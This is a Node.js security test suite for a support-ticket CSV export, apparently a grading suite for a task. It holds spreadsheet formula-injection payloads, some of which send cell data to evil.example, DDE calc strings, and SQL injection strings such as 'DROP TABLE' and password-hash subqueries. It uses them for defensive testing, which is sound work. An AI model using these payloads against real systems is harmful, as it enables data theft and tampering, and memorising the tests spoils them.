import { test } from "node:test";
import assert from "node:assert/strict";
import { withServer, records } from "./helpers.mjs";

const num = (v) => String(v).replace(/^'/, "");
const byNumber = (recs) => Object.fromEntries(recs.map((r) => [num(r.number), r]));

test("S01_viewer_no_internal_notes", () => withServer(async ({ exportCsv, ticket, comment }) => {
  const id = ticket({ subject: "Refund request" });
  comment(id, "Customer says the product broke", { created_at: "2026-03-11T09:00:00.000Z" });
  comment(id, "INTERNAL: approve refund, they are a reseller", { internal: 1, created_at: "2026-03-12T09:00:00.000Z" });
  const r = await exportCsv("", "vera");
  assert.equal(r.status, 200, r.text);
  assert.ok(!r.text.includes("legacy IdP"), "viewer export contains an internal note");
  assert.ok(!r.text.includes("approve refund"), "viewer export contains an internal note");
  const cols = await exportCsv("columns=number,last_comment", "vera");
  assert.ok(cols.status !== 200 || !cols.text.includes("approve refund"));
  if (cols.status === 200) {
    const recs = byNumber(records(cols.rows));
    assert.ok(["Have you tried the new SSO login link?", ""].includes(recs["1"].last_comment), `viewer last_comment ${recs["1"].last_comment}`);
  }
  const counts = await exportCsv("columns=number,comment_count", "vera");
  if (counts.status === 200) {
    const recs = byNumber(records(counts.rows));
    assert.ok(["2", "'2"].includes(recs["1"].comment_count), `viewer comment_count counts internal notes: ${recs["1"].comment_count}`);
  }
}));

test("S02_viewer_no_contact_details", () => withServer(async ({ exportCsv }) => {
  for (const q of ["", "columns=number,requester_email", "columns=requester_email"]) {
    const r = await exportCsv(q, "vera");
    assert.ok(r.status === 200 || r.status === 400 || r.status === 403, `${q} gave ${r.status}`);
    assert.ok(!/@client\.test|@bigcorp\.test/.test(r.text), `viewer export (${q || "default"}) contains customer emails`);
  }
}));

test("S03_soft_deleted_excluded", () => withServer(async ({ exportCsv, ticket }) => {
  const r = await exportCsv("", "aaron");
  assert.ok(!r.text.includes("cheap watches"), "deleted ticket exported");
  const recs = byNumber(records(r.rows));
  assert.ok(!r.text.includes("pasted the wrong customer data"), "deleted comment exported");
  assert.equal(recs["2"].last_comment, "Why was I charged twice?");
  assert.equal(num(recs["2"].comment_count), "1", "deleted comments counted");
  // A ticket whose requester was deleted (erasure request): their name and email are gone from exports.
  ticket({ subject: "From a deleted customer", requester_id: 3 });
  const erased = await exportCsv("", "aaron");
  assert.ok(!/Old Lead|old@lead\.test/.test(erased.text), "a deleted customer's name or email was exported");
  const closed = await exportCsv("status=closed", "aaron");
  assert.equal(records(closed.rows).length, 0);
}));

test("S04_tenant_isolation", () => withServer(async ({ exportCsv }) => {
  for (const q of ["", "requester_id=4", "assignee_id=6", "q=Printer", "status=open&priority=urgent"]) {
    const r = await exportCsv(q, "ada");
    assert.ok(r.status === 200 || r.status === 400, `${q} gave ${r.status}`);
    assert.ok(!/Printer on fire|Globex internal|Gary Lee|Gus Moreau/.test(r.text), `Acme export (${q || "default"}) contains Globex data`);
  }
  const g = await exportCsv("", "gus", 2);
  assert.ok(!/Cannot log in|Carla/.test(g.text));
}));

test("S05_formula_injection", () => withServer(async ({ exportCsv, ticket, comment, db }) => {
  const payloads = ['=HYPERLINK("http://evil.example/?x="&A1,"Click")', "+1+cmd|' /C calc'!A0", "-2+3+cmd|' /C calc'!A0",
    "@SUM(1+1)*cmd|' /C calc'!A0", "\t=1+1", "\r=1+1"];
  for (const p of payloads) ticket({ subject: p });
  const t = ticket({ subject: "Normal subject" });
  comment(t, "=IMPORTXML(CONCAT(\"http://evil.example/?\",A2),\"//a\")");
  db.prepare("UPDATE customers SET name = '=cmd|'' /C calc''!A0' WHERE id = 2").run();
  const r = await exportCsv("", "aaron");
  assert.equal(r.status, 200);
  const cells = r.rows.slice(1).flat();
  const bad = cells.filter((c) => /^[=+\-@\t\r]/.test(c));
  assert.deepEqual(bad, [], "cells a spreadsheet would evaluate");
  // Content must still be there (not dropped).
  assert.ok(cells.some((c) => c.includes("HYPERLINK")), "subject was dropped instead of neutralized");
}));

test("S06_csv_structure", () => withServer(async ({ exportCsv, ticket }) => {
  ticket({ subject: 'Broken, "again"\nnumber,subject\n999,"injected row"' });
  const r = await exportCsv("columns=number,subject", "aaron");
  assert.equal(r.status, 200);
  const rows = r.rows.slice(1);
  assert.equal(rows.length, 4, `expected 4 tickets, parsed ${rows.length} rows`);
  assert.ok(rows.every((row) => row.length === 2));
  assert.ok(rows.some((row) => row[1].includes('Broken, "again"') && row[1].includes("injected row")));
  assert.ok(!rows.some((row) => row[0] === "999"));
}));

test("S07_columns_allowlist", () => withServer(async ({ exportCsv }) => {
  for (const cols of ["number,password_hash", "(SELECT password_hash FROM users LIMIT 1)", "number,(SELECT group_concat(password_hash) FROM users)",
    "number,u.password_hash", "number,tenant_id", "*", "number,subject FROM users --"]) {
    const r = await exportCsv(`columns=${encodeURIComponent(cols)}`, "aaron");
    assert.ok(!r.text.includes("scrypt$"), `columns=${cols} leaked password hashes`);
    assert.ok(r.status === 400, `columns=${cols} gave ${r.status}`);
  }
}));

test("S08_sort_and_filter_injection", () => withServer(async ({ exportCsv }) => {
  for (const q of ["sort=(SELECT password_hash FROM users)", "sort=number;DROP TABLE tickets", "order=asc,(SELECT 1)", "sort=t.tenant_id"]) {
    const r = await exportCsv(q, "ada");
    assert.equal(r.status, 400, `${q} gave ${r.status}`);
  }
  for (const q of ["created_from=" + encodeURIComponent("2026-01-01' OR '1'='1"), "created_to=" + encodeURIComponent("2026-12-31') OR 1=1 --"),
    "status=" + encodeURIComponent("open' OR '1'='1"), "assignee_id=" + encodeURIComponent("3 OR 1=1")]) {
    const r = await exportCsv(q, "ada");
    assert.ok(r.status === 400 || r.status === 200, `${q} gave ${r.status}`);
    assert.ok(!/Printer on fire|cheap watches|scrypt\$/.test(r.text), `${q} escaped the tenant/deleted filters`);
    if (r.status === 200) assert.ok(records(r.rows).length <= 3, `${q} returned extra rows`);
  }
  const all = await exportCsv("q=" + encodeURIComponent("%' OR 1=1 --"), "ada");
  assert.ok(all.status === 200 || all.status === 400);
  if (all.status === 200) assert.equal(records(all.rows).length, 0);
}));

test("S09_export_audited", () => withServer(async ({ exportCsv, db }) => {
  const r = await exportCsv("status=open", "aaron");
  assert.equal(r.status, 200);
  const rows = db.prepare("SELECT * FROM audit_log WHERE action LIKE '%export%'").all();
  assert.equal(rows.length, 1, "export not audited");
  assert.equal(rows[0].tenant_id, 1);
  assert.equal(rows[0].actor_id, 3);
}));
